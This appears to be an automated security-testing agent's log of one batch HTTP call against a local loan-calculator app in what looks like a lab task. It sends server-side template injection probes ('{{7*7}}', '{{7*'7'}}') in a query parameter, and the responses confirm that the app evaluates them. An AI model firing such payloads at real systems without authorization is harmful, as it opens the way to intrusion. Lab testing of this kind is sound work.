# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Identifier**: ssti_probe_total_loan_payments
- **Call ID**: 3KvYG1lLZ626e9pjTcrHuUDcAAd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32890
concurrent: 3
delay-seconds: 0
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.atZ0Ow.5F6h7p9N-FTxPFTJH-hjqoggkBo'
https: auto
max-body-size: 4096
method: GET
paths: |-
    /total_loan_payments?principal=ctrl&payment=100&term=60
    /total_loan_payments?principal=%7B%7B7%2A7%7D%7D&payment=100&term=60
    /total_loan_payments?principal=%7B%7B7%2A%277%27%7D%7D&payment=100&term=60
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 3
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/3] /total_loan_payments?principal=%7B%7B7%2A%277%27%7D%7D&payment=100&term=60 -> Status: 200, Size: 136 bytes
[info] [2/3] /total_loan_payments?principal=%7B%7B7%2A7%7D%7D&payment=100&term=60 -> Status: 200, Size: 131 bytes
[info] [1/3] /total_loan_payments?principal=ctrl&payment=100&term=60 -> Status: 200, Size: 133 bytes
[info] === Batch Request Summary ===
[info] Total: 3, Success: 3, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-209421809.txt
[info] === Batch HTTP Request Results ===
Total Requests: 3
Successful: 3
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /total_loan_payments?principal=%7B%7B7%2A%277%27%7D%7D&payment=100&term=60
Status: 200
Size: 136 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 19:50:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 136


        { "loan_principal": "7777777" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #2 ---
Path: /total_loan_payments?principal=%7B%7B7%2A7%7D%7D&payment=100&term=60
Status: 200
Size: 131 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 19:50:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 131


        { "loan_principal": "49" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #1 ---
Path: /total_loan_payments?principal=ctrl&payment=100&term=60
Status: 200
Size: 133 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 19:50:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "ctrl" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /total_loan_payments?principal=%7B%7B7%2A%277...   200      136       
[info] 2      /total_loan_payments?principal=%7B%7B7%2A7%7D...   200      131       
[info] 1      /total_loan_payments?principal=ctrl&payment=1...   200      133       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
